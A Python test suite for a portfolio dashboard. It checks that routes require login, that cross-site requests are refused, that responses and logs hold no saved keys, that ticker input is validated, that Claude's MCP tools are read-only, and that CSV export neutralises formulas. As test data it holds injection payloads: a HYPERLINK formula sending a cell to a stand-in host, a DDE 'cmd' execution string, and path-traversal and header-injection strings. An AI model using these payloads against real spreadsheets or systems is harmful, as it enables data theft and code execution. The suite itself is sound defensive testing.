"""Every address the app answers on, walked one by one.

  * with a password set, nothing but the login page, its files and the
    health check answers without signing in. The list is read from the app
    itself, so an address added later is checked too;
  * a change sent by a page of another website is refused, on every address
    that changes something;
  * no answer holds a saved key, token or password in full, also when a
    broker's error text has one in it;
  * text that is not a ticker is not sent to Yahoo or saved as one;
  * a name that a spreadsheet would run as a formula is exported as text;
  * the tools Claude gets (in the chat and over MCP) only read.
"""

import contextlib
import csv
import io
import json
import os
import re
import shutil
import tempfile
import unittest
import urllib.error
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

import requests
from starlette.routing import Mount, Route
from starlette.testclient import TestClient

from backend import cache, connections, datafiles, main, reports, security
from tests.test_mcp import sample_world

HERE = "http://localhost:8000"
# (path, method) pairs that answer without a login, on purpose (main._PUBLIC)
OPEN = {("/login", "GET"), ("/login", "POST"), ("/healthz", "GET"), ("/healthz", "HEAD"),
        ("/enablebanking/callback", "GET")}


def routes(listed=None):
    """(path with every {part} filled in, method) for each address of the
    app, those of the routers it includes too."""
    for r in main.app.routes if listed is None else listed:
        included = getattr(r, "original_router", None)       # how FastAPI keeps include_router()
        if included is not None:
            yield from routes(included.routes)
        elif isinstance(r, Route) and not isinstance(r, Mount):
            path = re.sub(r"\{[^}]+\}", "x", r.path)
            for method in sorted(r.methods or ()):
                yield path, method


class SignInTest(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        for p in (mock.patch.object(datafiles, "DATA_DIR", Path(tmp.name)),
                  mock.patch.object(main, "_DASH_PASS", "correct horse battery"),
                  mock.patch.object(main, "_DASH_USER", "admin"),
                  mock.patch.object(main, "_logins", security.LoginLimiter()),
                  mock.patch.object(security, "_ended", None),
                  mock.patch.dict(os.environ, {"RENDER": "", "MCP_TOKEN": ""})):
            p.start()
            self.addCleanup(p.stop)
        self.client = TestClient(main.app, base_url=HERE, follow_redirects=False, raise_server_exceptions=False)

    def test_the_list_of_addresses_is_read(self):
        found = set(routes())
        self.assertGreater(len(found), 80, sorted(found))
        for known in (("/api/portfolio", "GET"), ("/api/upload/x", "POST"), ("/api/connections/x", "DELETE"),
                      ("/api/chat", "POST"), ("/api/backup/restore", "POST"), ("/api/traderepublic/login", "POST")):
            self.assertIn(known, found)

    def test_nothing_answers_without_signing_in(self):
        for path, method in routes():
            if (path, method) in OPEN or path == "/mcp":
                continue
            with self.subTest(path=path, method=method):
                r = self.client.request(method, path)
                if path.startswith("/api"):
                    self.assertEqual(r.status_code, 401, r.text[:200])
                    self.assertEqual(r.text, "Authentication required")
                else:
                    self.assertEqual((r.status_code, r.headers.get("location")), (307, "/login"))

    def test_claudes_address_needs_its_own_token(self):
        self.assertEqual(self.client.post("/mcp", json={}).status_code, 404)      # off without MCP_TOKEN
        with mock.patch.dict(os.environ, {"MCP_TOKEN": "t" * 40}):
            self.assertEqual(self.client.post("/mcp", json={}).status_code, 401)
            r = self.client.post("/mcp", json={}, headers={"Authorization": "Bearer " + "x" * 40})
            self.assertEqual(r.status_code, 401)

    def test_a_change_from_another_website_is_refused_on_every_address(self):
        self.client.post("/login", data={"username": "admin", "password": "correct horse battery"})
        self.assertEqual(self.client.get("/api/session").status_code, 200)
        changing = [(p, m) for p, m in routes() if m in ("POST", "PUT", "PATCH", "DELETE") and p != "/mcp"]
        self.assertGreater(len(changing), 25)
        for path, method in changing:
            for origin in ("https://elsewhere.example", "null", "http://localhost:9999"):
                with self.subTest(path=path, method=method, origin=origin):
                    r = self.client.request(method, path, headers={"Origin": origin})
                    self.assertEqual(r.status_code, 403, r.text[:200])
                    self.assertIn("another website", r.text)


class SecretsTest(unittest.TestCase):
    """Saved keys and tokens, and what the app answers."""

    SECRETS = {"flex": "flex-token-0123456789abcdef", "claude": "sk-ant-api03-" + "A1b2" * 12,
               "t212": "t212-key-0123456789abcdef", "t212s": "t212-secret-fedcba9876543210",
               "github": "ghp_0123456789abcdefghijABCDEFGHIJ012345", "news": "newsapi-0123456789abcdef",
               "mcp": "mcp-token-" + "z9" * 20, "dash": "dashboard-secret-" + "q7" * 12,
               "wise": "wise-token-0123456789abcdef"}

    @classmethod
    def setUpClass(cls):
        sample_world(cls)

    def setUp(self):
        self.dir = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.dir, True)
        s = self.SECRETS
        from backend import chat, prefs

        def refused(url, **kw):      # the error text of `requests` holds the whole address, IBKR's token and all
            raise requests.ConnectionError(f"Max retries exceeded with url: {url}?t={s['flex']}&q=123456&v=3 "
                                           f"(headers: {kw.get('headers')})")

        def t212_down(url, **kw):
            raise requests.ConnectionError(f"Max retries exceeded with url: {url}")

        def offline(req, **kw):      # news feeds, NewsAPI, GitHub: nothing leaves this computer in a test
            raise urllib.error.URLError(f"no network in tests ({getattr(req, 'full_url', req)}, {getattr(req, 'headers', {})})")
        for p in (mock.patch.object(datafiles, "_SEARCH_DIRS", [self.dir]),
                  mock.patch.object(datafiles, "DATA_DIR", self.dir),
                  mock.patch.object(connections, "_file", lambda name: self.dir / name),
                  mock.patch.object(chat, "DATA_DIR", self.dir),
                  mock.patch.object(main.github_sync, "push_vault_async", lambda: None),
                  mock.patch("backend.connectors.live.requests.get", refused),
                  mock.patch("backend.connectors.trading212._session.get", t212_down),
                  mock.patch("urllib.request.urlopen", offline),
                  mock.patch.dict(os.environ, {"T212_API_KEY": s["t212"], "T212_API_SECRET": s["t212s"],
                                               "GITHUB_TOKEN": s["github"], "NEWSAPI_KEY": s["news"],
                                               "MCP_TOKEN": s["mcp"], "DASHBOARD_SECRET": s["dash"],
                                               "ANTHROPIC_API_KEY": ""})):
            p.start()
            self.addCleanup(p.stop)
        for d in (connections._cache, connections._failed, connections._inflight, connections._read_cache):
            d.clear()
            self.addCleanup(d.clear)
        (self.dir / "claude.json").write_text(json.dumps({"api_key": s["claude"]}), encoding="utf-8")
        connections.add(connections.new({"id": "ibkr", "name": "Interactive Brokers"}, "api", "ibkr_flex", "IBKR", "",
                                        {"token": s["flex"], "query_id": "123456"}))
        connections.add(connections.new({"id": "wise", "name": "Wise"}, "api", "wise", "Wise", "",
                                        {"token": s["wise"]}))
        datafiles.refresh()
        cache.clear()
        self.addCleanup(datafiles.refresh)
        self.addCleanup(cache.clear)
        self.client = TestClient(main.app, base_url=HERE, raise_server_exceptions=False)

    @contextlib.contextmanager
    def logged(self):
        """Everything the app logs meanwhile, as one text (in .text afterwards)."""
        import logging
        out = SimpleNamespace(text="")
        with self.assertLogs("stock_overview", level="DEBUG") as logs:
            logging.getLogger("stock_overview").debug("start")
            yield out
        out.text = "\n".join(logs.output)

    def assert_clean(self, where: str, text: str):
        for name, secret in self.SECRETS.items():
            self.assertNotIn(secret, text, f"{where} holds the {name} secret")
            self.assertNotIn(secret[-12:], text, f"{where} holds the end of the {name} secret")

    def test_the_secrets_are_really_there(self):
        self.assertIn(self.SECRETS["flex"], (self.dir / "connections.json").read_text(encoding="utf-8"))
        r = self.client.get("/api/connections").json()
        self.assertEqual({c["label"] for c in r["connections"]}, {"IBKR", "Wise"})
        self.assertTrue(self.client.get("/api/chat/status").json()["ready"])

    def test_no_answer_holds_a_secret(self):
        asked = 0
        for path, method in routes():
            if method != "GET" or path in ("/api/backup", "/logout", "/mcp", "/enablebanking/callback"):
                continue        # /api/backup is the user's own download of everything, keys included
            with self.subTest(path=path):
                with self.logged() as logs:
                    r = self.client.get(path)
                self.assertLess(r.status_code, 600)
                self.assert_clean(path, r.text)
                self.assert_clean(f"the log of {path}", logs.text)
                asked += 1
        self.assertGreater(asked, 50)

    def test_refreshing_a_failing_account_says_why_without_the_key(self):
        for c in connections.load_all():
            with self.logged() as logs:
                r = self.client.post(f"/api/connections/{c['id']}/refresh", headers={"Origin": HERE})
            self.assertEqual(r.status_code, 200, r.text[:200])
            self.assertIn("Could not reach", r.json()["connection"]["error"])
            self.assert_clean("the refresh answer", r.text)
            self.assert_clean("the log", logs.text)
        self.assert_clean("the notes on the dashboard", self.client.get("/api/portfolio").text)

    def test_claudes_tools_show_no_secret_and_only_read(self):
        from backend import mcp_server, mcp_tools
        from tests.test_mcp import TOOL_ARGS
        def files() -> dict:
            out = {p.name: p.read_bytes() for p in self.dir.iterdir() if p.is_file()}
            # the app notes each account's last status in this file; the accounts and their keys must stay
            out["connections.json"] = [(c["id"], c["label"], c["credentials"])
                                       for c in json.loads(out["connections.json"])["connections"]]
            return out
        before = files()
        for fn in mcp_tools.TOOLS:
            with self.subTest(tool=fn.__name__):
                self.assert_clean(fn.__name__, mcp_tools.to_text(fn(**TOOL_ARGS.get(fn.__name__, {}))))
        after = files()
        kept_by_the_app = {"tickers_found.json", "sectors.json", "app_state.json"}     # lookups, not the user's data
        for name in set(before) - kept_by_the_app:
            self.assertEqual(after.get(name), before[name], name)
        self.assertEqual(set(after) - set(before) - kept_by_the_app, set())
        self.assertIs(mcp_server._READ_ONLY.read_only_hint, True)
        self.assertTrue(all(fn.__name__.startswith(("get_", "list_")) for fn in mcp_tools.TOOLS))


class TickerTextTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        sample_world(cls)

    def setUp(self):
        self.dir = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.dir, True)
        from backend import watch
        for p in (mock.patch.object(datafiles, "_SEARCH_DIRS", [self.dir]),
                  mock.patch.object(datafiles, "DATA_DIR", self.dir),
                  mock.patch.object(watch, "DATA_DIR", self.dir),
                  mock.patch.object(main.github_sync, "push_vault_async", lambda: None)):
            p.start()
            self.addCleanup(p.stop)
        datafiles.refresh()
        self.addCleanup(datafiles.refresh)
        self.client = TestClient(main.app, base_url=HERE, raise_server_exceptions=False)

    def test_only_a_ticker_is_asked_of_yahoo(self):
        with mock.patch.object(main.market, "news", return_value=[{"title": "T"}]) as news, \
                mock.patch.object(main.market, "ticker_history", return_value=[1.0, 2.0]) as hist:
            for ok in ("AAPL", "RMV.L", "BRK-B", "%5EGSPC", "EURUSD=X", "asml.as"):
                self.assertEqual(self.client.get(f"/api/news/{ok}").json(), [{"title": "T"}], ok)
                self.assertEqual(self.client.get(f"/api/ticker_history/{ok}").json(), [1.0, 2.0], ok)
            n = news.call_count
            for bad in ("AAPL%3Fx=1", "a%20b", "..%5Cv1", "x" * 30, "AAPL%23frag", "%40elsewhere.example"):
                self.assertEqual(self.client.get(f"/api/news/{bad}").json(), [], bad)
                self.assertEqual(self.client.get(f"/api/ticker_history/{bad}").json(), [], bad)
            self.assertEqual(news.call_count, n)             # before: each of these went to Yahoo
            self.assertEqual(hist.call_count, n)

    def test_only_a_ticker_is_saved_on_the_watchlist(self):
        post = lambda **data: self.client.post("/api/watchlist", data=data, headers={"Origin": HERE})   # noqa: E731
        for bad in ("<img src=x>", "x" * 5000, "AAPL?x=1", "a b"):
            r = post(ticker=bad, name="N")
            self.assertEqual(r.status_code, 400, bad[:20])
            self.assertIn("not a ticker", r.json()["detail"])
        self.assertFalse((self.dir / "watchlist.json").exists())
        self.assertEqual(post(ticker="RMV.L", name="Rightmove " + "x" * 500).status_code, 200)
        saved = json.loads((self.dir / "watchlist.json").read_text(encoding="utf-8"))["tickers"]
        self.assertEqual([t["ticker"] for t in saved], ["RMV.L"])
        self.assertEqual(len(saved[0]["name"]), 120)

    def test_the_watchlist_search_sends_at_most_64_characters(self):
        from backend import watch
        with mock.patch.object(watch, "_yahoo_search", return_value=[]) as yahoo:
            self.client.get("/api/search", params={"q": "y" * 5000})
        self.assertEqual(yahoo.call_args[0][0], "y" * 64)


    def test_odd_ticker_text_from_a_file_or_a_broker_is_not_looked_up(self):
        from backend import sources, watch
        from backend.connectors.base import Holding
        from backend.positions import Trade
        odd = ("AAPL?x=1", "../v8/x", "A B", "x" * 30, "<b>", "AAPL\nHost: elsewhere.example")
        ok = ("AAPL", "RMV.L", "brk-b", "^GSPC", "EURUSD=X", "BTC-EUR", "")
        held = sources._checked_holdings([Holding("B", t, "Name", 1.0, 2.0) for t in odd + ok])
        self.assertEqual([h.ticker for h in held], [""] * len(odd) + list(ok))       # before: all sent to Yahoo
        self.assertEqual({h.name for h in held}, {"Name"})                           # the holdings themselves stay
        trades = sources._checked_trades([Trade("2024-01-02", "X", "N", "BUY", 1.0, 2.0, ticker=t) for t in odd + ok])
        self.assertEqual([t.ticker for t in trades], [""] * len(odd) + list(ok))
        (self.dir / "watchlist.json").write_text(json.dumps(
            {"tickers": [{"ticker": t, "name": "N"} for t in odd + ok + (5, None)]}), encoding="utf-8")
        self.assertEqual([t["ticker"] for t in watch._load_raw()[0]], [t for t in ok if t])


class ExportTest(unittest.TestCase):
    def test_a_name_that_is_a_formula_is_exported_as_text(self):
        rows = [{"name": name, "ticker": "AAA", "isin": "", "brokers": ["B"], "quantity": 2, "price": 3.5,
                 "currency": "EUR", "value_eur": 7.0, "profit_eur": -1.25, "profit_pct": -15.0, "daily_eur": -0.5}
                for name in ('=HYPERLINK("https://elsewhere.example/?"&A2,"x")', "+1+cmd|' /C calc'!A0", "-2+3",
                             "@SUM(1)", "\tx", "Alpha & Co", "3M")]
        got = list(csv.reader(io.StringIO(reports.holdings_csv(rows))))[1:]
        self.assertEqual([r[0][:2] for r in got[:5]], ["'=", "'+", "'-", "'@", "'\t"])     # before: run as formulas
        self.assertEqual([r[0] for r in got[5:]], ["Alpha & Co", "3M"])
        self.assertEqual(got[0][4:], ["2", "3.5", "EUR", "7.0", "-1.25", "-15.0", "-0.5"])  # numbers stay numbers


if __name__ == "__main__":
    unittest.main()
